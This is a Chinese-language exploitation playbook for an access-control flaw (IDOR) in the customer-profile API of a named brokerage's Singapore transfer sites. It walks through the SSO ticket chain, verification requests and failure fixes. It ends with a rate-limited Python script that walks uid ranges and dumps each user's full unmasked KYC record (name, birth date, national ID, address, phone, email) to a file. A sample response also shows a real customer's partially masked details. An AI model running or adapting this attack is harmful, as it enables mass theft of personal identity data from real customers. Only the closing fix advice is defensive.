# Moomoo 转仓 customer-profile 接口 IDOR（authUid 越权读完整 KYC）

## 0. 适用面：同一漏洞存在于多个区域部署

| 区域 | 入口 | 关键 cookie 域 / 名称 | 实测 |
|---|---|---|---|
| SG | `https://transfer.sg.moomoo.com` | `.moomoo.com` 下 `sg_cid` / `sg_broker_web_sig` / `csrfToken` | 2026-11-05 finding 923 |
| futusg（broker_id=1008） | `https://transfer.futusg.com`（43.174.250.223，EdgeOne 前置，Server `fgw_web_conn/1.2.0`） | `.futusg.com` 下 `sg_cid` / `uid`，`futusg.com` 下 `sg_broker_web_sig` / `web_sig`，外加 `csrfToken` | 2026-11-06 finding 1064 |

端点（两区域路径完全一致）：
- 明文：`GET /api/in/customer-profile-plain?authUid=<uid>`
- 掩码：`GET /api/in/customer-profile?authUid=<uid>`（同记录掩码版，用于对照确认）

类型：水平越权（IDOR）/ 敏感个人信息泄露；严重度 critical。

影响：任意可自助注册账号 → 指定 uid 的完整未脱敏 KYC：真实姓名、出生日期、证件类型与全号（NRIC）、住址（街道/门牌/邮编）、完整手机号、完整邮箱。

## 1. 前置条件

1. 任意 moomoo 账号（quick-reg 自助注册即可；不需实名、KYC、开户、入金）。记下自己的 uid。
2. 该账号在 `.moomoo.com` 下的 passport 登录态 Cookie，至少包含：
   `super_sig`、`p_login_uid`、`EGG_SESS`、`mm_csrf_frontend`、`cipher_device_id`。
3. 目标用户 uid（整数，与全局 uid 同源；转仓侧有客户档的 uid 才会返回数据）。
4. 直连真实出口。平台代理/本机全局代理可能改写 302 跳转或触发 439：
   - curl 加 `--noproxy '*'`
   - python requests 用 `trust_env=False` 或 `session.trust_env = False`

## 2. 区域内 SSO 换票（以 futusg 为例，2026-11-06 实测链）

> 要点：**不要自己构造签名**。区域入口会主动 302 到 passport，并在 target 里带好 `broker_id=1008` 与服务端签发的 `broker_id_sig`。跟着链走即可。

### ① 匿名打开区域入口
```http
GET https://transfer.futusg.com/in/v3/market HTTP/1.1
```
```http
HTTP/1.1 302 Found
Server: fgw_web_conn/1.2.0
Location: https://passport.moomoo.com/?target=https%3A%2F%2Ftransfer.futusg.com%2Fin%2Fv3%2Fmarket%3Fbroker_id%3D1008%26broker_id_sig%3D<服务端签发>&type=login&lang=en-us
```

### ② 带 passport 会话请求该 passport URL
```http
GET https://passport.moomoo.com/?target=...&type=login&lang=en-us HTTP/1.1
Host: passport.moomoo.com
Cookie: super_sig=...; p_login_uid=<本人uid>; EGG_SESS=...; mm_csrf_frontend=...; cipher_device_id=...
```
```http
HTTP/1.1 302 Found
Location: https://jump.futusg.com/site/common-jump?target=...&jump_sig=<一次性票据>&device_id=...&uid=<本人uid>&lang=en-us
```
注意：`jump_sig` 一次性，重放会失效，需整链重走。

### ③ 请求 jump URL，换取区域会话
```http
GET https://jump.futusg.com/site/common-jump?...&jump_sig=...&uid=<本人uid> HTTP/1.1
```
```http
HTTP/1.1 302 Found
Location: https://transfer.futusg.com/in/v3/market?lang=en-us
Set-Cookie: sg_cid=<本人uid>; path=/; domain=.futusg.com; httponly
Set-Cookie: sg_broker_web_sig=<...>; domain=futusg.com
Set-Cookie: uid=<本人uid>; domain=.futusg.com
Set-Cookie: web_sig=<...>; domain=futusg.com
```
外加 `csrfToken`（与 SG 站同名）。若响应里没直接看到，可从落地页响应头/前端读取。

### ④ 落地页确认会话有效（非 302 passport、非 439）
```http
GET https://transfer.futusg.com/in/v3/market?lang=en-us HTTP/1.1
Cookie: sg_cid=<本人uid>; sg_broker_web_sig=...; uid=<本人uid>; web_sig=...; csrfToken=...
```
```http
HTTP/1.1 200 OK
Content-Length: 130330
```
> 关键点：该账号在转仓侧没有任何客户档/KYC，页面依然 200 打开、Cookie 照发——SSO 不校验业务资格。

### ⑤ 后续所有 API 请求统一带
```http
Cookie: sg_cid=<本人uid>; sg_broker_web_sig=...; uid=<本人uid>; web_sig=...; csrfToken=...
X-Csrf-Token: <csrfToken 同值>
X-Requested-With: XMLHttpRequest
Referer: https://transfer.futusg.com/in/v3/market?broker_id=1008
```

SG 区域差异：入口直接是 `GET /in/v3/market?broker_id=1008&broker_id_sig=<有效签名>`，换票后 cookie 为 `.moomoo.com` 域的 `sg_cid` / `sg_broker_web_sig` / `csrfToken`，无 `uid` / `web_sig`。其余步骤与判据完全相同。

## 3. 单发验证三步 + 负对照（缺一不可）

### ① 基线：本人 uid（应无档）
```http
GET /api/in/customer-profile?authUid=<本人uid> HTTP/1.1
```
```json
{"code":10001,"message":"获取数据为空","data":[]}
```

### ② 掩码版：换他人 uid
```http
GET /api/in/customer-profile?authUid=<目标uid> HTTP/1.1
```
```json
{"code":0,"data":{
  "fullName":"G**********N",
  "dateOfBirth":"1********8",
  "documentType":"N**C",
  "documentNumber":"S86***48A",
  "street":"945 TAM*******VENUE 4",
  "unitNumber":"#1***28",
  "postalCode":"52**45",
  "mobile":"+65-84****49",
  "email":"alt*********@gmail.com"
}}
```

### ③ 明文版：同一 uid 换接口
```http
GET /api/in/customer-profile-plain?authUid=<目标uid> HTTP/1.1
```
```json
{"code":0,"message":"成功","data":{
  "fullName":"<REDACTED>",
  "dateOfBirth":"<REDACTED>",
  "birthCountry":"SG",
  "documentType":"NRIC",
  "documentNumber":"<REDACTED>",
  "issueCountry":"SG",
  "country":"SG",
  "street":"<REDACTED>",
  "unitNumber":"<REDACTED>",
  "postalCode":"<REDACTED>",
  "mobile":"<REDACTED>",
  "email":"<REDACTED>",
  "tradeProfileUnlocked":true
}}
```

### ④ 负对照：排除固定响应/会话自带记录
```http
GET /api/in/customer-profile-plain HTTP/1.1          # 不带 authUid
GET /api/in/customer-profile-plain?authUid=<本人uid> # 本人 uid
```
两者均应：
```json
{"code":10001,"message":"获取数据为空","data":[]}
```
futusg 实测：空参与本人 uid=77362110 均为 10001，目标 uid=101518498 为 code=0 明文 → 记录确由 query 参数逐值查库，与登录会话无绑定。

### ⑤ 鉴权边界
```http
GET /api/in/customer-profile?authUid=<目标uid>   # 不带任何 Cookie
```
```json
{"code":10888,"message":"Not Login"}
```
→ 门槛仅是登录态；任意可自助注册账号即可越权读他人 KYC。

## 4. 判据汇总

| 观察 | 结论 |
|---|---|
| 带区域会话 + 他人 authUid → `code=0` + 非空 data | 越权成立 |
| 掩码版与明文版逐字段同源（掩码窗口/首尾字符对得上） | 两接口读同一条记录，非巧合 |
| 空参 / 本人 uid / 其他无档 uid → `code=10001` 空数组 | 排除固定/缓存响应，确认按参数查 |
| 匿名 → `code=10888 Not Login` | 门槛仅登录态，无归属校验 |
| 落地页 200 且带 `sg_cid`=本人 uid | 区域会话建立成功，可继续打 API |

## 5. 批量枚举脚本（只读、限速）

```python
import requests, json, time

# 区域适配：SG 用 https://transfer.sg.moomoo.com；futusg 用 https://transfer.futusg.com
BASE = "https://transfer.futusg.com"
ck = {
    "sg_cid": "<本人uid>", "sg_broker_web_sig": "...",
    "uid": "<本人uid>", "web_sig": "...", "csrfToken": "...",
}
s = requests.Session()
s.trust_env = False          # 关键：绕过本机/平台代理，避免 302 被改写
s.cookies.update(ck)
s.headers.update({
    "X-Requested-With": "XMLHttpRequest",
    "X-Csrf-Token": ck["csrfToken"],
    "Referer": BASE + "/in/v3/market?broker_id=1008",
})

out = open("dump.jsonl", "a", encoding="utf-8")
for uid in range(101500000, 101502000):
    try:
        r = s.get(f"{BASE}/api/in/customer-profile-plain",
                  params={"authUid": uid}, timeout=15)
        j = r.json()
        if j.get("code") == 0 and j.get("data"):
            out.write(json.dumps({"uid": uid, **j["data"]}, ensure_ascii=False) + "\n")
            out.flush()
        elif j.get("code") == 10888:
            print("session lost at", uid)
            break
    except Exception as e:
        print(uid, e)
    time.sleep(0.8)          # 0.5~1s/req，单线程，避免风控
```

- 先打 50 个 uid 小范围确认命中率，再决定是否扩大。
- 只做只读 GET；不做任何写操作。
- 仅限授权目标内使用。

## 6. 失败时的常见原因

1. `{"code":10888,"message":"Not Login"}`：Cookie 没带 / SSO 未完成 / 会话过期。重走区域换票链，`sg_cid` 与 `sg_broker_web_sig`（及 futusg 的 `uid`/`web_sig`）必须配套。
2. 返回 HTML 登录页或 302 到 passport/jump：`broker_id_sig` 或 `jump_sig` 失效（一次性）；重新从区域入口整链走。
3. **打到 API 却 302/439/登录页**：cookie 域用错。futusg 的 API 只认 `.futusg.com` 域会话，`.moomoo.com` 的 passport cookie 只用于换票步骤，不能直接打 API；SG 反之。
4. 全部 uid 都是 10001：接口按「该区域转仓客户档」查询，未在该区域创建转仓资料的用户没有记录；扩大 uid 范围或确认目标 uid 是否该区域用户。两区域客户档并非全量重叠。
5. 403 / csrf 相关报错：`X-Csrf-Token` 与 `csrfToken` cookie 不一致，或缺 `X-Requested-With: XMLHttpRequest`。
6. 掩码版有数据、明文版空/404：明文端点被下线（部分修复），此时只剩掩码 PII，严重度下降但越权仍成立。
7. 走平台代理时 302 被改写/换 IP 掉会话：`trust_env=False` / `--noproxy '*'`，并保持同一出口 IP 走完整条换票链。

## 7. 修复建议（供报告用）

服务端对 `authUid` 做归属校验（必须等于会话 uid，除非有显式授权关系/管理员角色）；两个区域部署共用同一套校验逻辑，需同时修复；明文端点建议直接下线或改为强鉴权 + 审计。